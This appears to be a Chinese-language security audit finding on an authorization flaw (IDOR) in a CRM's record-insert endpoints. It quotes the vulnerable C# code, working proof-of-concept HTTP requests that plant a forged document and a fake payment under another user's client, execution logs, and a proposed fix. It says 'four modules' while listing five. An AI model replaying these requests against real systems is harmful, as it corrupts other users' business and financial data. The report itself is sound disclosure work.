# M-4 `Client_File.Set_Insert` 不校验 `ClientID` 归属

| 项 | 值 |
|---|---|
| **严重性** | Medium (CVSS 3.1 估算 5.4 — `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:L`) |
| **漏洞类型** | CWE-639 越权访问 (IDOR) / CWE-862 缺失授权 |
| **前置条件** | 任意已登录账号 + 知道目标 `ClientID` |
| **影响** | 向**他人客户**名下植入文档记录；污染他人数据、可作社工跳板 |
| **位置** | `src_HRTL_Client/HRTL_Client/Client_File.cs:335-372` |
| **PCAP** | `pcap/M3M4-client-file-idor.pcapng`（11.1 KB）、`pcap/M4b-money-insert-idor.pcapng`（2.0 KB） |
| **执行日志** | `pcap/M3M4-client-file-idor.log`、`pcap/M4b-money-insert-idor.log` |
| **重放脚本** | `probe_M3.sh`、`probe_M4b.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 漏洞代码

`Client_File.cs:335-372`：

```csharp
public async Task<string> Set_Insert(string Data)
{
    Obj_Client_File hr = sc.JsonToObj<Obj_Client_File>(Data);
    var (obj_Client_File, list) = await h_Form.Check_Add(hr, "Client_File");

    // ← 唯一的校验：ClientID 不能为空
    if (string.IsNullOrEmpty(obj_Client_File.ClientID))
    {
        list.Add(new Msg { Num = list.Count + 1, Content = "ClientID 不能为空" });
    }
    if (list.Count == 0)
    {
        string text = Guid.NewGuid().ToString("N");
        string sql = "INSERT INTO [HR_Client_File]([ClientID],[FileID],[Signatory],[FileName],...) "
                   + "VALUES('" + sc.DBstr(obj_Client_File.ClientID) + "',...";   // ← 直接用请求体的 ClientID
```

只检查了 `ClientID` **非空**，没有检查"这个客户是否属于当前用户"。

同文件的 `Get_Where`（`:610`）对非管理员会加

```sql
AND (B.[UserName]='<me>' COLLATE NOCASE OR B.[Share]=1)
```

—— 读路径有隔离，**写路径没有**。这是"读写权限不一致"的典型缺陷。

## 2. 利用与证据

```http
# 甲向乙的客户 CID_B 名下插入一份文档记录
POST /AJAX/Data.ashx
Cookie: userToken=mematok      # memo_a
FormName=Client_File&Command=Insert
Data={"ClientID":"CID_B","FileName":"攻击者植入的文件.pdf","Signatory":"甲"}
→ True
```

执行日志（文件名因 curl 的 GBK 编码显示为百分号转义，不影响结论）：

```
== M-4 Client_File Set_Insert 不校验 ClientID 归属 (可向他人客户挂文档) ==
True
-- 乙的客户下现在挂了几份文档 --
[('CID_B', '乙的机密合同.pdf', '乙'),
 ('CID_B', '%B9%A5%BB%F7%D5%DF%D6%B2%C8%EB%B5%C4%CE%C4%BC%FE.pdf', '%BC%D7')]
```

乙的客户下原本只有 1 份文档，现在多了甲插入的第 2 份。

## 3. 这不是单点，是一批（已逐一核对方法体）

对全部 `Client_*` 从表逐个提取 `Set_Insert(string Data)` 方法体做花括号配平后检查，结果：

| 文件 | 目标表 | 查归属 | 仅判空 |
|---|---|---|---|
| `Client_File.cs` | `HR_Client_File` | 否 | 是 |
| `Client_Remind.cs` | `HR_Client_Remind` | 否 | 是 |
| `Money.cs` | `HR_Money` | 否 | 是 |
| `Note.cs` | `HR_Note` | 否 | 否（连判空都没有） |
| `Client_Discuss.cs` | `HR_Client_Discuss_Re` | 否 | 否 |

**四个模块无归属校验。** 其中 `Money`（回款）影响最大，已实测：

```http
# 甲向乙的客户 CID_B 插入一条 ¥99,999 的伪造回款
POST /AJAX/Data.ashx
Cookie: userToken=mematok      # memo_a
FormName=Money&Command=Insert
Data={"ClientID":"CID_B","Content":"attacker-payment","Moneys":"99999","MoneyDate":"2026-12-07"}
→ True
```

```
-- 乙的客户名下现在的回款记录 --
[('CID_B', 'attacker-payment', 99999.0)]
```

乙的客户原先没有任何回款记录，现在被凭空挂上一笔 99999 元。

## 4. 危害

- **数据污染**：向他人客户的档案里塞入伪造文档记录，破坏业务数据可信度；
- **社工/钓鱼跳板**：文档记录带"签署人"与文件名，可诱导客户经理点开或据此误判客户意向；
- **审计误导**：日志记的是"添加客户文档"，看不出操作者本无权访问该客户；
- 影响完整性而非机密性，且需要知道 `ClientID`，故定 Medium；
- **`Money` 的影响高于文档投毒**：伪造回款直接影响销售业绩统计、提成计算与财务对账，且与 **H-2** 的读越权叠加后可"先读客户再伪造回款"。

## 5. 修复

```csharp
// 写之前先校验归属：该 ClientID 必须在当前用户可见范围内
string clientId = obj_Client_File.ClientID;
string check = "SELECT 1 FROM [HR_Client] B WHERE B.[ClientID]=$cid AND B.[Del]=0 AND " + await Get_Where(...);
using var cmd = conn.CreateCommand();
cmd.CommandText = check;
cmd.Parameters.AddWithValue("$cid", clientId);
if (cmd.ExecuteScalar() == null) return "无权操作该客户";
```

要点：

1. **读写用同一套归属校验** —— 把 `Get_Where` 抽成可复用的"当前用户对该客户的访问权"判定，所有增删改查都调用它；
2. 不要用"外键存在"代替"有权访问外键"；
3. **必须修复的四个模块（已核对方法体，确认无归属校验）**：`Client_File`、`Client_Remind`、`Money`、`Note`、`Client_Discuss`；其余从表的 `Set_Insert` 入口结构不同（多为重载或其他方法名），需单独复核；
4. 审计日志应记录"操作者 + 目标 ClientID + 当时是否具备权限"。
